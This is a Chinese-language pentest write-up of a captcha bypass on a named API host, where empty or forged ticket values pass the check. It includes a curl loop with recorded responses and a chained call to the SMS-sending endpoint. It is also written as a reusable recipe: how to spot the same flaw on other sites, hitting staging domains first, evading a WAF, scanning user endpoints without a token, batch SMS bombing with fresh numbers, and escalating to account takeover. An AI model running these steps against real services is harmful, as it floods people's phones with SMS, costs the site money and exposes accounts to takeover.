# 服务端未校验第三方验证码：/api/v1/user/captcha 空 ticket 直接返回成功

## 0. 结论（一句话）
该接口是空实现/被短路：不读 `ticket`、不读 `randstr`、不校验手机号，任何输入都回 `{"code":200,"msg":"操作成功","data":200}`。因此短信发送与手机号登录的人机校验层等于不存在，唯一限制是短信服务商的天级额度。

## 1. 适用面（换目标怎么认）
- 自研 API，统一响应风格 `{"code":...,"msg":"...","data":...}`（Spring Boot + 全局 Result 包装）。
- 登录/注册前置短信验证码，前端接了腾讯天御/防水墙（字段 `ticket` + `randstr`）、极验或 hCaptcha。
- 路径形态：`/api/v1/user/captcha`、`/api/v1/user/sendPhoneCode`、`/api/v1/user/login`。
- 前端 bundle 里 grep 得到 `ticket`、`randstr`、`captcha` 三个字段名。

## 2. 前置条件
- 目标 443 可达。
- 无需账号、Token、有效验证码 ticket。
- 执行机若有 HTTP 代理，curl 加 `--noproxy '*'`。
- staging 域名（bate/test/dev）往往比生产更松，先打这些。

## 3. 复现步骤（5 组对照矩阵）

```bash
T=https://api.jiaotuai.cn

for d in \
  '{}' \
  '{"phone":""}' \
  '{"phone":"13000000000","ticket":"","randstr":""}' \
  '{"phone":"13000000000","ticket":"aaaa","randstr":"bbbb"}' \
  '{"phone":"99999999999","ticket":"x","randstr":"y"}'
do
  printf '%s -> ' "$d"
  curl -sk --noproxy '*' -X POST "$T/api/v1/user/captcha" \
    -H 'Content-Type: application/json' --data "$d"
  echo
done
```

实测输出（5/5 完全一致）：
```
{}                                            -> {"code":200,"msg":"操作成功","data":200}
{"phone":""}                                  -> {"code":200,"msg":"操作成功","data":200}
{"phone":"13000000000","ticket":"","randstr":""} -> {"code":200,"msg":"操作成功","data":200}
{"phone":"13000000000","ticket":"aaaa","randstr":"bbbb"} -> {"code":200,"msg":"操作成功","data":200}
{"phone":"99999999999","ticket":"x","randstr":"y"}       -> {"code":200,"msg":"操作成功","data":200}
```
一个真正校验的实现在缺 ticket 时应返回非 200 的 code 或“验证码错误”；伪造 ticket 应验签失败。

## 4. 串下游业务接口，证明门禁没拦住

```bash
curl -sk --noproxy '*' -X POST "$T/api/v1/user/sendPhoneCode" \
  -H 'Content-Type: application/json' \
  -d '{"phone":"13800138001","countryCode":"86"}'
```

实测：`{"code":500,"msg":"触发号码天级流控Permits:40","data":null}`

判据（关键）：返回的是**短信业务侧/上游侧错误**，不是“验证码错误/未通过”。这说明请求已穿过验证码门禁、进入短信发送子系统。
- `Permits:40` 表示服务商对该号码/账号的天级额度为 40 条；
- 换新号码会重新获得额度 → 在额度内可持续触发短信，构成短信轰炸面；
- 即使额度耗尽，也不影响“验证码校验被短路”这个结论。

## 5. 判定成立的三条（全中才落 finding）
1. 空 body → `code=200` / `data=200`；
2. 空 ticket + 空 randstr → 同上；
3. 随机垃圾 ticket → 同上，且下游 `sendPhoneCode` 返回上游业务错误（非验证码错误）。

补充第 4 条（更强）：不存在号码 `99999999999` 也返回成功，说明连手机号合法性都没校验。

## 6. 失败时的常见原因
| 现象 | 原因 | 处置 |
|---|---|---|
| code != 200 + “验证码校验失败” | 该版本已加服务端校验 | 转前端验证码识别（算术/滑块），或找同站另一套 login/register 接口 |
| nginx 403 / 405 / 404 SPA 页 | 接口不在该 vhost | 从前端 JS 取真实前缀，或换 bate/staging/v2 域名 |
| sendPhoneCode 返回“手机号格式错误” | countryCode 与位数不匹配（+86 需 11 位，+1 需 10 位） | 按目标国家改号段，别用固定号码硬套 |
| 202 + 无任何 JSON | 命中 WAF 拦截页 | 换 UA/代理，或改用 HTTP/1.1 |
| 只能到“限额已达” | 短信供应商日额度耗尽 | 结论仍成立（门禁未拦），落库写清未实际送达 |
| 本机代理有回显差异 | 代理改写请求 | `curl --noproxy '*'` |

## 7. 扩展数据收集
- 前台 bundle：`grep -oE '(ticket|randstr|TencentCaptcha|captcha)' app.*.js` 找其它同样只做前端校验的接口。
- 同一响应风格下，把 `/api/v1/user/*` 全量无 Token 扫一遍：`sendPhoneCode` / `register` / `resetPassword` / `bindPhone` / `changePhone` 常与 captcha 同批漏检。
- 若 sendPhoneCode 无号码级频控，则等同于短信轰炸面：先取 captcha 门禁的通过状态，再批量提交不同号码。
- 若 login 支持手机号+短信验证码，则 captcha 被短路 + 验证码可枚举/可爆破时，可能进一步升级为账号接管面（需单独验证验证码位数、过期时间与失败计数）。